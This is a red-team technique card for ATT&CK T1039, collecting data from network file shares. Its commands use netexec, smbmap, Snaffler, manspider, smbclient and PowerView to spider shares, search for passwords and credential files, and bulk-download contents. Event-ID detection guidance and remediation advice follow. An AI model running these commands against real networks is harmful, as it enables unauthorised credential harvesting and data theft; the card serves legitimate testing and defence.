---
id: COL-NETWORK-SHARE-COLLECTION
title: "Data from Network Shared Drives"
category: collection
attack: ["T1039", "T1119"]
platforms: ["windows", "ad", "network", "linux"]
tags: ["smb", "file-shares", "snaffler", "spidering"]
tools: ["snaffler", "netexec", "smbmap", "smbclient", "manspider"]
risk: medium
---
# Data from Network Shared Drives

> **ATT&CK:** T1039, T1119 · **Category:** Collection · **Platforms:** windows, ad, network, linux · **OPSEC risk:** medium

## Overview

Once a foothold has share access, over-permissioned SMB/NFS file servers are one of the richest collection sources on an internal engagement: scripts, backups, config files, GPP, PII and plaintext credentials routinely sit in readable shares. Operators spider every reachable share, index interesting files by name/content, and bulk-copy hits. The volume of file reads is what makes this noisy, so content-matching tools are tuned to surface secrets fast rather than copy everything.

## Commands

```bash
# Enumerate and index all readable files across every share; metadata JSON is written locally for triage before any download.
nxc smb <TARGET> -u <USER> -p '<PASSWORD>' -M spider_plus -o READ_ONLY=true
# Recursively list a share's contents and effective READ/WRITE permissions to map where loot and write access live.
smbmap -u <USER> -p '<PASSWORD>' -d <DOMAIN> -H <TARGET> -R <SHARE> --depth 5
# Auto-discover domain shares from AD and classify files by regex (keys, creds, config) with severity; -s console, -o log, -y TSV.
Snaffler.exe -s -o C:\Windows\Temp\s.log -y
# Content-search accessible shares for keywords inside specific file types, downloading only matching documents.
manspider <TARGET> -u <USER> -p '<PASSWORD>' -c 'password' 'connectionstring' -e docx xlsx config xml
# Non-interactive recursive download of an entire share once a high-value target is identified.
smbclient //<TARGET>/<SHARE> -U '<DOMAIN>\<USER>%<PASSWORD>' -c 'recurse ON; prompt OFF; mget *'
# Map a share with native tooling and grep for secrets in config/script files without third-party binaries.
net use Z: \\<TARGET>\<SHARE> /user:<DOMAIN>\<USER> <PASSWORD> && findstr /S /I /M "password" Z:\*.config Z:\*.xml Z:\*.ps1
# PowerView hunts all domain shares for files whose names match sensitive patterns.
powershell -c "Find-InterestingDomainShareFile -Include *cred*,*secret*,*.kdbx,*.ppk"
```

## Detection & OPSEC

Each authenticated share touch produces Windows Security 4624 (logon type 3) and, with object-access/file-share auditing enabled, 5140 (share accessed) and 5145 (detailed file-share access, logging the relative target path and access mask); bulk reads also raise 4663. Snaffler, manspider and spider_plus are extremely noisy — they authenticate to many shares and open thousands of files in minutes, a pattern no human browsing produces and a strong signal for any UEBA/SIEM rule counting distinct files or hosts per account per interval. Canary/honey files (e.g. Canarytokens) fire the moment a greedy spider reads them. On the wire this is a burst of SMB2 CREATE/READ to TCP/445, and renamed binaries still generate the same access events. It is quieter to query the spider_plus index first and pull only a handful of files than to mget whole shares.

## Remediation

Enable file-share and object-access auditing (5140/5145) on file servers and alert when one account reads files across many shares or hosts in a short window, or reads a honey file. Apply least-privilege share and NTFS ACLs: remove Everyone/Authenticated Users, and periodically re-attest share permissions. Sweep shares with secret scanners and remove plaintext credentials, GPP passwords and private keys; rotate anything found. Deploy canary files in likely-targeted locations. Enforce SMB signing, disable SMBv1, and segment so workstations cannot reach file servers or each other on 445 except where required. Classify/label sensitive documents and apply endpoint/network DLP to flag bulk copies.

## References

- https://attack.mitre.org/techniques/T1039/
- https://github.com/SnaffCon/Snaffler
- https://www.netexec.wiki/smb-protocol/spidering-shares

